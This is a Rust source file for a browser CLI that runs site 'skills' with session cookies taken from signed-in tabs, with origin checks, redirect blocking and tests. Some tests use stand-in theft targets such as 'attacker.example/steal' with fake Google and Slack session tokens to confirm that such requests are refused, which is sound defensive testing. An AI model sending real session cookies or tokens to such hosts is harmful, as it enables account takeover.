//! CLI for built-in Site API skills:
//! - `ferryx-cli browser skills list [--json]`
//! - `ferryx-cli browser skills show <name> [--json]`
//! - `ferryx-cli browser skills run <skill> <action> [--browser-id <id>] [--arg k=v]... [--json]`
//!
//! Security invariants:
//! - Session cookies are ONLY read through the running browser's existing `browser cookies`
//!   authority path (enforcing paired controller credentials and exact-origin eval grants).
//! - Private-profile tabs are never used to supply cookies to skills.
//! - Cookies are strictly domain-filtered via [`CookieHeader::build_for_url`], and HTTP
//!   redirects never forward `Cookie` or `Authorization` headers across origins.

use std::collections::BTreeMap;
use std::time::Duration;

use serde_json::{json, Value};

use ferryx_browser::browser::model::BrowserSessionSummary;
use ferryx_browser::browser::skills::{
    catalog, is_domain_allowed, normalize_host, CookieHeader, HttpMethod, SkillCookie,
    SkillExecutionPlan, SkillHttpRequest, SkillHttpResponse, SkillInvocationMeta,
};

use crate::ipc::browser_cli::{send_browser_cli_request, BrowserCliRequest, BrowserCliResponse};

pub const BROWSER_SKILLS_CLI_USAGE: &str = "usage:\n  \
  ferryx-cli browser skills list [--json]\n  \
  ferryx-cli browser skills show <name> [--json]\n  \
  ferryx-cli browser skills run <skill> <action> [--browser-id <id>] [--arg k=v]... [--json]";

/// Route sentinel returned by `parse_browser_cli` when `browser skills` is invoked directly.
#[allow(dead_code)]
pub(crate) const BROWSER_SKILLS_ROUTE: &str =
    "`browser skills` is handled by parse_browser_skills_cli";

/// Cap on upstream HTTP body bytes buffered by `browser skills run` (4 MiB).
const MAX_SKILL_RESPONSE_BYTES: usize = 4 * 1024 * 1024;
const MAX_SAME_ORIGIN_REDIRECTS: usize = 3;

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum BrowserSkillsCliCommand {
    List {
        json: bool,
    },
    Show {
        name: String,
        json: bool,
    },
    Run {
        skill: String,
        action: String,
        browser_id: Option<String>,
        controller: Option<String>,
        args: BTreeMap<String, String>,
        json: bool,
    },
}

/// Parses `ferryx-cli browser skills <list|show|run> ...`; returns `None` for any other
/// `browser` subcommand.
pub fn parse_browser_skills_cli<I, T>(args: I) -> Option<Result<BrowserSkillsCliCommand, String>>
where
    I: IntoIterator<Item = T>,
    T: AsRef<str>,
{
    let args: Vec<String> = args
        .into_iter()
        .map(|arg| arg.as_ref().to_string())
        .collect();
    if args.get(1).is_none_or(|arg| arg != "browser")
        || args.get(2).is_none_or(|arg| arg != "skills")
    {
        return None;
    }
    Some(parse_browser_skills_subcommand(&args[3..]))
}

fn parse_kv_arg(raw: &str) -> Result<(String, String), String> {
    let Some((k, v)) = raw.split_once('=') else {
        return Err(format!(
            "invalid `--arg` value `{raw}`: expected `key=value`"
        ));
    };
    let key = k.trim();
    if key.is_empty() {
        return Err(format!(
            "invalid `--arg` value `{raw}`: key cannot be empty"
        ));
    }
    Ok((key.to_owned(), v.to_owned()))
}

fn parse_browser_skills_subcommand(args: &[String]) -> Result<BrowserSkillsCliCommand, String> {
    let sub = args
        .first()
        .map(String::as_str)
        .ok_or_else(|| BROWSER_SKILLS_CLI_USAGE.to_owned())?;
    let rest = &args[1..];
    match sub {
        "list" => {
            let mut json_out = false;
            for arg in rest {
                match arg.as_str() {
                    "--json" => json_out = true,
                    other => {
                        return Err(format!("unknown option `{other}`\n{BROWSER_SKILLS_CLI_USAGE}"));
                    }
                }
            }
            Ok(BrowserSkillsCliCommand::List { json: json_out })
        }
        "show" => {
            let mut name: Option<String> = None;
            let mut json_out = false;
            for arg in rest {
                match arg.as_str() {
                    "--json" => json_out = true,
                    flag if flag.starts_with("--") => {
                        return Err(format!("unknown option `{flag}`\n{BROWSER_SKILLS_CLI_USAGE}"));
                    }
                    positional => {
                        if name.is_some() {
                            return Err(format!(
                                "unexpected extra argument `{positional}`\n{BROWSER_SKILLS_CLI_USAGE}"
                            ));
                        }
                        name = Some(positional.trim().to_owned());
                    }
                }
            }
            let name = name
                .filter(|s| !s.is_empty())
                .ok_or_else(|| format!("missing skill name\n{BROWSER_SKILLS_CLI_USAGE}"))?;
            Ok(BrowserSkillsCliCommand::Show {
                name,
                json: json_out,
            })
        }
        "run" => {
            let mut positional: Vec<String> = Vec::new();
            let mut browser_id: Option<String> = None;
            let mut controller: Option<String> = None;
            let mut kv_args: BTreeMap<String, String> = BTreeMap::new();
            let mut json_out = false;
            let mut i = 0;
            while i < rest.len() {
                let arg = rest[i].as_str();
                if arg == "--json" {
                    json_out = true;
                    i += 1;
                } else if arg == "--browser-id" {
                    let val = rest
                        .get(i + 1)
                        .filter(|v| !v.starts_with("--") && !v.trim().is_empty())
                        .ok_or_else(|| {
                            format!("missing value for --browser-id\n{BROWSER_SKILLS_CLI_USAGE}")
                        })?;
                    browser_id = Some(val.trim().to_owned());
                    i += 2;
                } else if let Some(val) = arg.strip_prefix("--browser-id=") {
                    if val.trim().is_empty() {
                        return Err(format!(
                            "missing value for --browser-id\n{BROWSER_SKILLS_CLI_USAGE}"
                        ));
                    }
                    browser_id = Some(val.trim().to_owned());
                    i += 1;
                } else if arg == "--controller" {
                    let val = rest
                        .get(i + 1)
                        .filter(|v| !v.starts_with("--") && !v.trim().is_empty())
                        .ok_or_else(|| {
                            format!("missing value for --controller\n{BROWSER_SKILLS_CLI_USAGE}")
                        })?;
                    controller = Some(val.trim().to_owned());
                    i += 2;
                } else if let Some(val) = arg.strip_prefix("--controller=") {
                    if val.trim().is_empty() {
                        return Err(format!(
                            "missing value for --controller\n{BROWSER_SKILLS_CLI_USAGE}"
                        ));
                    }
                    controller = Some(val.trim().to_owned());
                    i += 1;
                } else if arg == "--arg" {
                    let val = rest.get(i + 1).ok_or_else(|| {
                        format!("missing value for --arg\n{BROWSER_SKILLS_CLI_USAGE}")
                    })?;
                    let (k, v) = parse_kv_arg(val)?;
                    kv_args.insert(k, v);
                    i += 2;
                } else if let Some(val) = arg.strip_prefix("--arg=") {
                    let (k, v) = parse_kv_arg(val)?;
                    kv_args.insert(k, v);
                    i += 1;
                } else if arg.starts_with("--") {
                    return Err(format!("unknown option `{arg}`\n{BROWSER_SKILLS_CLI_USAGE}"));
                } else {
                    positional.push(arg.to_owned());
                    i += 1;
                }
            }
            if positional.len() != 2 {
                return Err(format!(
                    "expected `<skill> <action>`\n{BROWSER_SKILLS_CLI_USAGE}"
                ));
            }
            Ok(BrowserSkillsCliCommand::Run {
                skill: positional[0].trim().to_owned(),
                action: positional[1].trim().to_owned(),
                browser_id,
                controller,
                args: kv_args,
                json: json_out,
            })
        }
        _ => Err(BROWSER_SKILLS_CLI_USAGE.to_owned()),
    }
}

/// Validates and selects a non-private browser tab whose origin matches `meta`.
/// Returns `(browser_id, verified_host)`.
pub fn select_authorized_tab(
    sessions: &[BrowserSessionSummary],
    explicit_browser_id: Option<&str>,
    meta: &SkillInvocationMeta,
) -> Result<(String, String), String> {
    let allowed_refs: Vec<&str> = meta
        .allowed_cookie_domains
        .iter()
        .map(String::as_str)
        .collect();
    let required_host = url::Url::parse(&meta.required_origin)
        .ok()
        .and_then(|u| u.host_str().map(normalize_host))
        .unwrap_or_default();

    let extract_verified_host = |tab: &BrowserSessionSummary| -> Option<String> {
        if tab.profile_id.is_private() {
            return None;
        }
        let parsed = url::Url::parse(tab.url.trim()).ok()?;
        if parsed.scheme() != "https" {
            return None;
        }
        let host = parsed.host_str().map(normalize_host)?;
        if is_domain_allowed(&host, &allowed_refs) {
            Some(host)
        } else {
            None
        }
    };

    if let Some(id) = explicit_browser_id {
        let tab = sessions
            .iter()
            .find(|s| s.browser_id == id)
            .ok_or_else(|| format!("browser tab `{id}` not found"))?;
        if tab.profile_id.is_private() {
            return Err(format!(
                "refused to read cookies from private browser tab `{id}`"
            ));
        }
        let host = extract_verified_host(tab).ok_or_else(|| {
            format!(
                "refused cross-origin cookie read: tab `{id}` is at `{}` which does not match required origin `{}`",
                tab.url, meta.required_origin
            )
        })?;
        return Ok((tab.browser_id.clone(), host));
    }

    // Prefer an active (non-suspended) exact-origin match, then any exact-origin match,
    // then any allowed-domain match.
    let mut best: Option<(u8, String, String)> = None;
    for tab in sessions {
        let Some(host) = extract_verified_host(tab) else {
            continue;
        };
        let exact = host == required_host;
        let score: u8 = match (exact, !tab.suspended) {
            (true, true) => 4,
            (true, false) => 3,
            (false, true) => 2,
            (false, false) => 1,
        };
        if best.as_ref().is_none_or(|(best_score, _, _)| score > *best_score) {
            best = Some((score, tab.browser_id.clone(), host));
        }
    }

    best.map(|(_, id, host)| (id, host)).ok_or_else(|| {
        format!(
            "no signed-in non-private browser tab found matching `{}`; open `{}` in Ferryx (or pass `--browser-id <id>`) and ensure an exact-origin eval grant exists",
            meta.required_origin, meta.required_origin
        )
    })
}

/// Re-verifies after reading cookies that `browser_id` is still a non-private HTTPS tab on the
/// exact `expected_host` selected before `Cookies` ran (closing the `List` -> `Cookies` TOCTOU).
pub fn verify_tab_host_unchanged(
    sessions: &[BrowserSessionSummary],
    browser_id: &str,
    expected_host: &str,
) -> Result<(), String> {
    let tab = sessions
        .iter()
        .find(|s| s.browser_id == browser_id)
        .ok_or_else(|| {
            format!("refused cookies: browser tab `{browser_id}` disappeared during cookie read")
        })?;
    if tab.profile_id.is_private() {
        return Err(format!(
            "refused cookies: browser tab `{browser_id}` is private"
        ));
    }
    let parsed = url::Url::parse(tab.url.trim()).map_err(|_| {
        format!(
            "refused cookies: browser tab `{browser_id}` navigated to an invalid URL `{}`",
            tab.url
        )
    })?;
    if parsed.scheme() != "https" {
        return Err(format!(
            "refused cookies: browser tab `{browser_id}` is no longer on HTTPS (`{}`)",
            tab.url
        ));
    }
    let current_host = parsed
        .host_str()
        .map(normalize_host)
        .unwrap_or_default();
    let want_host = normalize_host(expected_host);
    if current_host != want_host {
        return Err(format!(
            "refused cookies: browser tab `{browser_id}` navigated from `{want_host}` to `{current_host}` during cookie read"
        ));
    }
    Ok(())
}

/// Fetches cookies through Ferryx's running browser CLI authority path (`BrowserCliRequest::Cookies`),
/// never bypassing origin grants or reading profile files directly.
async fn fetch_authorized_cookies(
    explicit_browser_id: Option<&str>,
    meta: &SkillInvocationMeta,
) -> Result<Vec<SkillCookie>, String> {
    let list_resp = send_browser_cli_request(BrowserCliRequest::List)
        .await
        .map_err(|e| e.to_string())?;
    let sessions = match list_resp {
        BrowserCliResponse::List { sessions } => sessions,
        BrowserCliResponse::Error { code, message, .. } => {
            return Err(format!("{code}: {message}"));
        }
        other => return Err(format!("unexpected browser list response: {other:?}")),
    };

    let (browser_id, tab_host) = select_authorized_tab(&sessions, explicit_browser_id, meta)?;

    let cookie_resp = send_browser_cli_request(BrowserCliRequest::Cookies {
        browser_id: browser_id.clone(),
        action: "get".to_owned(),
        name: None,
        value: None,
        domain: None,
        path: None,
    })
    .await
    .map_err(|e| e.to_string())?;

    let entries = match cookie_resp {
        BrowserCliResponse::CookieEntries { cookies } => cookies,
        BrowserCliResponse::Error { code, message, .. } => {
            return Err(format!("{code}: {message}"));
        }
        other => return Err(format!("unexpected browser cookies response: {other:?}")),
    };

    // Re-verify the tab's live URL/host after reading cookies to prevent `List` -> `Cookies`
    // TOCTOU from stamping another origin's cookies onto `tab_host`.
    let verify_resp = send_browser_cli_request(BrowserCliRequest::List)
        .await
        .map_err(|e| e.to_string())?;
    let refreshed_sessions = match verify_resp {
        BrowserCliResponse::List { sessions } => sessions,
        BrowserCliResponse::Error { code, message, .. } => {
            return Err(format!("{code}: {message}"));
        }
        other => return Err(format!("unexpected browser list response: {other:?}")),
    };
    verify_tab_host_unchanged(&refreshed_sessions, &browser_id, &tab_host)?;

    // Stamp cookies strictly as host-only for exact `tab_host` (never promoted to parent apex).
    Ok(entries
        .iter()
        .map(|entry| SkillCookie::from_browser_entry(entry, &tab_host))
        .collect())
}

/// Executes one [`SkillHttpRequest`] using `reqwest`, strictly enforcing allowed cookie domains
/// and blocking cross-origin redirects (exact origin equality on authenticated requests).
pub async fn execute_skill_http(
    client: &reqwest::Client,
    req: &SkillHttpRequest,
    cookies: &[SkillCookie],
) -> Result<SkillHttpResponse, String> {
    let initial_url =
        url::Url::parse(&req.url).map_err(|e| format!("invalid skill request URL: {e}"))?;
    let has_auth_header = req.headers.iter().any(|(name, _)| {
        name.eq_ignore_ascii_case("authorization")
            || name.eq_ignore_ascii_case("cookie")
            || name.eq_ignore_ascii_case("proxy-authorization")
    });
    let allowed_refs: Vec<&str> = req
        .allowed_cookie_domains
        .iter()
        .map(String::as_str)
        .collect();

    let mut current_url = req.url.clone();
    let mut current_method = req.method;
    let mut current_body = req.body.clone();

    for hop in 0..=MAX_SAME_ORIGIN_REDIRECTS {
        let cookie_header = if req.requires_cookies {
            let built = CookieHeader::build_for_url(&current_url, &allowed_refs, cookies)
                .map_err(|e| e.to_string())?;
            if built.is_empty() {
                None
            } else {
                Some(built)
            }
        } else {
            None
        };
        let is_authenticated = req.requires_cookies || has_auth_header || cookie_header.is_some();

        let mut builder = match current_method {
            HttpMethod::Get => client.get(&current_url),
            HttpMethod::Post => client.post(&current_url),
        };
        for (name, value) in &req.headers {
            builder = builder.header(name.as_str(), value.as_str());
        }
        if let Some(ch) = &cookie_header {
            builder = builder.header(reqwest::header::COOKIE, ch.as_header_value());
        }
        if let Some(body) = &current_body {
            builder = builder.body(body.clone());
        }

        let mut response = builder
            .send()
            .await
            .map_err(|e| format!("skill HTTP request failed: {e}"))?;
        let status = response.status().as_u16();

        if matches!(status, 301 | 302 | 303 | 307 | 308) {
            if hop == MAX_SAME_ORIGIN_REDIRECTS {
                return Err(format!("too many redirects (HTTP {status})"));
            }
            let Some(location) = response
                .headers()
                .get(reqwest::header::LOCATION)
                .and_then(|v| v.to_str().ok())
            else {
                return Err(format!("HTTP {status} redirect without Location header"));
            };
            let base = url::Url::parse(&current_url).map_err(|e| e.to_string())?;
            let next = base
                .join(location)
                .map_err(|e| format!("invalid redirect URL: {e}"))?;
            let next_str = next.as_str();
            let lower = next_str.to_ascii_lowercase();
            if lower.contains("accounts.google.com/servicelogin")
                || lower.contains("accounts.google.com/v3/signin")
            {
                return Err(
                    "authentication required: upstream redirected to Google sign-in page".into(),
                );
            }
            if is_authenticated && next.origin() != initial_url.origin() {
                return Err(format!(
                    "refused cross-origin redirect from `{}` to `{}` on authenticated skill request",
                    initial_url.origin().ascii_serialization(),
                    next.origin().ascii_serialization()
                ));
            }
            let next_host = next
                .host_str()
                .map(normalize_host)
                .ok_or_else(|| "redirect target has no host".to_owned())?;
            if next.scheme() != "https"
                || !next.username().is_empty()
                || next.password().is_some()
                || !is_domain_allowed(&next_host, &allowed_refs)
            {
                return Err(format!(
                    "refused cross-origin redirect to `{}` while executing skill request",
                    next.origin().ascii_serialization()
                ));
            }
            if status == 303 || (matches!(status, 301 | 302) && current_method == HttpMethod::Post)
            {
                current_method = HttpMethod::Get;
                current_body = None;
            }
            current_url = next.into();
            continue;
        }

        let content_type = response
            .headers()
            .get(reqwest::header::CONTENT_TYPE)
            .and_then(|v| v.to_str().ok())
            .map(str::to_owned);

        let mut buf = Vec::new();
        while let Some(chunk) = response
            .chunk()
            .await
            .map_err(|e| format!("failed reading skill response body: {e}"))?
        {
            if buf.len().saturating_add(chunk.len()) > MAX_SKILL_RESPONSE_BYTES {
                return Err(format!(
                    "upstream response exceeded maximum allowed size ({MAX_SKILL_RESPONSE_BYTES} bytes)"
                ));
            }
            buf.extend_from_slice(&chunk);
        }

        return Ok(SkillHttpResponse {
            status,
            content_type,
            body: String::from_utf8_lossy(&buf).into_owned(),
        });
    }

    Err("skill HTTP request failed to complete".into())
}

fn build_skill_http_client() -> Result<reqwest::Client, String> {
    reqwest::Client::builder()
        .timeout(Duration::from_secs(30))
        .redirect(reqwest::redirect::Policy::none())
        .user_agent(format!("Ferryx-Browser/{}", env!("FERRYX_APP_VERSION")))
        .build()
        .map_err(|e| format!("failed to build HTTP client: {e}"))
}

/// Formats `browser skills list` output.
pub fn format_skills_list(json_out: bool) -> Result<String, String> {
    let skills = catalog::list_skills();
    if json_out {
        let items: Vec<Value> = skills
            .iter()
            .map(|s| {
                json!({
                    "name": s.name,
                    "title": s.title,
                    "summary": s.summary,
                    "requiredOrigin": s.required_origin,
                    "requiresCookies": s.requires_cookies,
                    "actions": s.actions.iter().map(|a| a.name).collect::<Vec<_>>(),
                })
            })
            .collect();
        return serde_json::to_string_pretty(&json!({ "skills": items })).map_err(|e| e.to_string());
    }
    let mut lines = Vec::with_capacity(skills.len());
    for s in skills {
        let actions = s
            .actions
            .iter()
            .map(|a| a.name)
            .collect::<Vec<_>>()
            .join(", ");
        lines.push(format!("{}\t{}\t[{}]", s.name, s.summary, actions));
    }
    Ok(lines.join("\n"))
}

/// Formats `browser skills show <name>` output.
pub fn format_skill_show(name: &str, json_out: bool) -> Result<String, String> {
    let spec = catalog::get_skill(name).ok_or_else(|| format!("unknown skill `{name}`"))?;
    if json_out {
        return serde_json::to_string_pretty(&spec).map_err(|e| e.to_string());
    }
    Ok(spec.doc_markdown.to_owned())
}

/// Executes a parsed `browser skills` command and returns stdout text.
pub async fn execute_browser_skills_cli(
    command: BrowserSkillsCliCommand,
) -> Result<String, String> {
    match command {
        BrowserSkillsCliCommand::List { json } => format_skills_list(json),
        BrowserSkillsCliCommand::Show { name, json } => format_skill_show(&name, json),
        BrowserSkillsCliCommand::Run {
            skill,
            action,
            browser_id,
            controller,
            args,
            json,
        } => {
            if let Some(ctrl) = controller {
                *crate::ipc::browser_cli::CLI_CONTROLLER.lock() = Some(ctrl);
            }
            let meta = catalog::describe_invocation(&skill, &action, &args)
                .map_err(|e| e.to_string())?;
            let cookies = if meta.requires_cookies {
                fetch_authorized_cookies(browser_id.as_deref(), &meta).await?
            } else {
                Vec::new()
            };
            let plan = catalog::build_execution(&skill, &action, &args, &cookies)
                .map_err(|e| e.to_string())?;
            let result_val = match plan {
                SkillExecutionPlan::Local(val) => val,
                SkillExecutionPlan::Http(req) => {
                    let client = build_skill_http_client()?;
                    let resp = execute_skill_http(&client, &req, &cookies).await?;
                    catalog::parse_response(&skill, &action, &args, &resp)
                        .map_err(|e| e.to_string())?
                }
            };
            if json {
                serde_json::to_string(&result_val).map_err(|e| e.to_string())
            } else {
                serde_json::to_string_pretty(&result_val).map_err(|e| e.to_string())
            }
        }
    }
}

/// Entry point invoked by `cli::dispatch::run_browser`.
pub fn run_browser_skills_cli(command: BrowserSkillsCliCommand) -> Result<(), String> {
    let runtime = tokio::runtime::Builder::new_current_thread()
        .enable_all()
        .build()
        .map_err(|error| error.to_string())?;
    let output = runtime.block_on(execute_browser_skills_cli(command))?;
    println!("{output}");
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;
    use ferryx_browser::browser::model::BrowserEngine;
    use ferryx_browser::browser::model::BrowserProfileId;

    fn tab(id: &str, url: &str, profile: BrowserProfileId) -> BrowserSessionSummary {
        BrowserSessionSummary {
            browser_id: id.into(),
            webview_label: String::new(),
            workspace_id: None,
            profile_id: profile,
            url: url.into(),
            title: None,
            visible: true,
            engine: BrowserEngine::Chromium,
            zoom_factor: 1.0,
            suspended: false,
        }
    }

    #[test]
    fn parses_skills_list_show_and_run_commands() {
        assert_eq!(
            parse_browser_skills_cli(["ferryx-cli", "browser", "skills", "list", "--json"]),
            Some(Ok(BrowserSkillsCliCommand::List { json: true }))
        );
        assert_eq!(
            parse_browser_skills_cli(["ferryx-cli", "browser", "skills", "show", "google-docs"]),
            Some(Ok(BrowserSkillsCliCommand::Show {
                name: "google-docs".into(),
                json: false,
            }))
        );
        let parsed = parse_browser_skills_cli([
            "ferryx-cli",
            "browser",
            "skills",
            "run",
            "google-docs",
            "read",
            "--browser-id",
            "b-1",
            "--arg",
            "url=https://docs.google.com/document/d/1AbCdEfGhIjKlMnOpQrStUvWxYz/edit",
            "--arg=format=md",
            "--json",
        ])
        .unwrap()
        .unwrap();
        let BrowserSkillsCliCommand::Run {
            skill,
            action,
            browser_id,
            args,
            json,
            ..
        } = parsed
        else {
            panic!("expected Run");
        };
        assert_eq!(skill, "google-docs");
        assert_eq!(action, "read");
        assert_eq!(browser_id.as_deref(), Some("b-1"));
        assert_eq!(args.get("format").map(String::as_str), Some("md"));
        assert!(json);
        assert!(parse_browser_skills_cli(["ferryx-cli", "browser", "list"]).is_none());
        assert!(parse_browser_skills_cli(["ferryx-cli", "browser", "skills", "run", "only-one"])
            .unwrap()
            .is_err());
    }

    #[test]
    fn select_authorized_tab_refuses_private_and_cross_origin_tabs() {
        let meta = catalog::describe_invocation("google-docs", "read", &BTreeMap::new()).unwrap();
        let tabs = vec![
            tab(
                "priv-1",
                "https://docs.google.com/document/d/abc",
                BrowserProfileId::Private,
            ),
            tab(
                "gh-1",
                "https://github.com/org/repo",
                BrowserProfileId::Default,
            ),
            tab(
                "docs-1",
                "https://docs.google.com/document/d/xyz",
                BrowserProfileId::Default,
            ),
        ];

        // Auto-select skips private and unrelated tabs.
        let (picked, host) = select_authorized_tab(&tabs, None, &meta).unwrap();
        assert_eq!(picked, "docs-1");
        assert_eq!(host, "docs.google.com");

        // Explicit private tab is refused.
        assert!(select_authorized_tab(&tabs, Some("priv-1"), &meta)
            .unwrap_err()
            .contains("private"));

        // Explicit cross-origin tab is refused.
        assert!(select_authorized_tab(&tabs, Some("gh-1"), &meta)
            .unwrap_err()
            .contains("cross-origin"));
    }

    #[test]
    fn list_and_show_formatters_work_for_all_builtin_skills() {
        let list_json = format_skills_list(true).unwrap();
        let parsed: Value = serde_json::from_str(&list_json).unwrap();
        assert_eq!(parsed["skills"].as_array().unwrap().len(), 7);

        let md = format_skill_show("youtube", false).unwrap();
        assert!(md.contains("# youtube"));
        assert!(format_skill_show("nonexistent", false).is_err());
    }

    #[tokio::test]
    async fn execute_skill_http_refuses_cross_origin_cookie_target_before_network() {
        let client = build_skill_http_client().unwrap();
        let req = SkillHttpRequest {
            method: HttpMethod::Get,
            url: "https://attacker.example/steal".into(),
            required_origin: "https://docs.google.com".into(),
            allowed_cookie_domains: vec!["docs.google.com".into(), "google.com".into()],
            headers: Vec::new(),
            body: None,
            requires_cookies: true,
        };
        let cookies = vec![SkillCookie::new("SID", "secret-sid", ".google.com")];
        let err = execute_skill_http(&client, &req, &cookies)
            .await
            .expect_err("cross-origin request with cookies must be refused before sending");
        assert!(err.contains("cross-origin"), "{err}");
    }

    #[test]
    fn verify_tab_host_unchanged_detects_toctou_navigation_and_private_switch() {
        let same = vec![tab(
            "docs-1",
            "https://docs.google.com/document/d/xyz",
            BrowserProfileId::Default,
        )];
        assert!(verify_tab_host_unchanged(&same, "docs-1", "docs.google.com").is_ok());

        // Navigated to another subdomain of google.com (must be rejected!).
        let moved_sub = vec![tab(
            "docs-1",
            "https://mail.google.com/mail/u/0",
            BrowserProfileId::Default,
        )];
        assert!(verify_tab_host_unchanged(&moved_sub, "docs-1", "docs.google.com")
            .unwrap_err()
            .contains("navigated"));

        // Navigated to HTTP or private profile.
        let downgraded = vec![tab(
            "docs-1",
            "http://docs.google.com/document/d/xyz",
            BrowserProfileId::Default,
        )];
        assert!(verify_tab_host_unchanged(&downgraded, "docs-1", "docs.google.com").is_err());

        let priv_tab = vec![tab(
            "docs-1",
            "https://docs.google.com/document/d/xyz",
            BrowserProfileId::Private,
        )];
        assert!(verify_tab_host_unchanged(&priv_tab, "docs-1", "docs.google.com").is_err());
    }

    #[tokio::test]
    async fn execute_skill_http_refuses_cross_origin_redirect_with_authorization_header() {
        use axum::{http::StatusCode, response::IntoResponse, routing::get, Router};

        let app = Router::new().route(
            "/start",
            get(|| async {
                (
                    StatusCode::FOUND,
                    [(axum::http::header::LOCATION, "https://other.google.com/steal")],
                )
                    .into_response()
            }),
        );
        let listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let addr = listener.local_addr().unwrap();
        let server = tokio::spawn(async move {
            let _ = axum::serve(listener, app).await;
        });

        let client = build_skill_http_client().unwrap();
        let req = SkillHttpRequest {
            method: HttpMethod::Get,
            url: format!("http://{addr}/start"),
            required_origin: format!("http://{addr}"),
            allowed_cookie_domains: vec!["google.com".into(), "127.0.0.1".into()],
            headers: vec![("Authorization".into(), "Bearer secret-token".into())],
            body: None,
            requires_cookies: false,
        };
        let err = execute_skill_http(&client, &req, &[])
            .await
            .expect_err("cross-origin redirect on authenticated request must be refused");
        assert!(
            err.contains("refused cross-origin redirect") && err.contains("authenticated"),
            "{err}"
        );
        server.abort();
    }

    #[test]
    fn slack_xoxc_with_verified_tab_host_only_cookies_builds_non_empty_cookie_header() {
        use ferryx_browser::browser::model::BrowserCookieEntry;

        let d_entry = BrowserCookieEntry {
            name: "d".into(),
            value: "xoxd-browser-session".into(),
        };
        let mut base_args = BTreeMap::new();
        base_args.insert(
            "token".into(),
            "xoxc-111111111111-222222222222-abcdef123456".into(),
        );

        // 1. Verified https://app.slack.com tab.
        let app_tabs = vec![tab(
            "slack-app",
            "https://app.slack.com/client/T1/C1",
            BrowserProfileId::Default,
        )];
        let app_meta = catalog::describe_invocation("slack", "auth.test", &base_args).unwrap();
        let (_, app_host) = select_authorized_tab(&app_tabs, None, &app_meta).unwrap();
        assert_eq!(app_host, "app.slack.com");
        let app_cookies = vec![SkillCookie::from_browser_entry(&d_entry, &app_host)];
        let SkillExecutionPlan::Http(app_req) =
            catalog::build_execution("slack", "auth.test", &base_args, &app_cookies).unwrap()
        else {
            panic!("expected HTTP");
        };
        assert_eq!(app_req.url, "https://app.slack.com/api/auth.test");
        let allowed: Vec<&str> = app_req
            .allowed_cookie_domains
            .iter()
            .map(String::as_str)
            .collect();
        let header = CookieHeader::build_for_url(&app_req.url, &allowed, &app_cookies).unwrap();
        assert!(!header.is_empty());
        assert!(header.has_cookie("d"));

        // 2. Verified https://acme.slack.com workspace tab.
        let acme_tabs = vec![tab(
            "slack-acme",
            "https://acme.slack.com/messages/general",
            BrowserProfileId::Default,
        )];
        let mut acme_args = base_args.clone();
        acme_args.insert("workspace".into(), "acme".into());
        let acme_meta = catalog::describe_invocation("slack", "auth.test", &acme_args).unwrap();
        let (_, acme_host) = select_authorized_tab(&acme_tabs, None, &acme_meta).unwrap();
        assert_eq!(acme_host, "acme.slack.com");
        let acme_cookies = vec![SkillCookie::from_browser_entry(&d_entry, &acme_host)];
        let SkillExecutionPlan::Http(acme_req) =
            catalog::build_execution("slack", "auth.test", &acme_args, &acme_cookies).unwrap()
        else {
            panic!("expected HTTP");
        };
        assert_eq!(acme_req.url, "https://acme.slack.com/api/auth.test");
        let acme_header =
            CookieHeader::build_for_url(&acme_req.url, &allowed, &acme_cookies).unwrap();
        assert!(!acme_header.is_empty());
        assert!(acme_header.has_cookie("d"));
    }
}
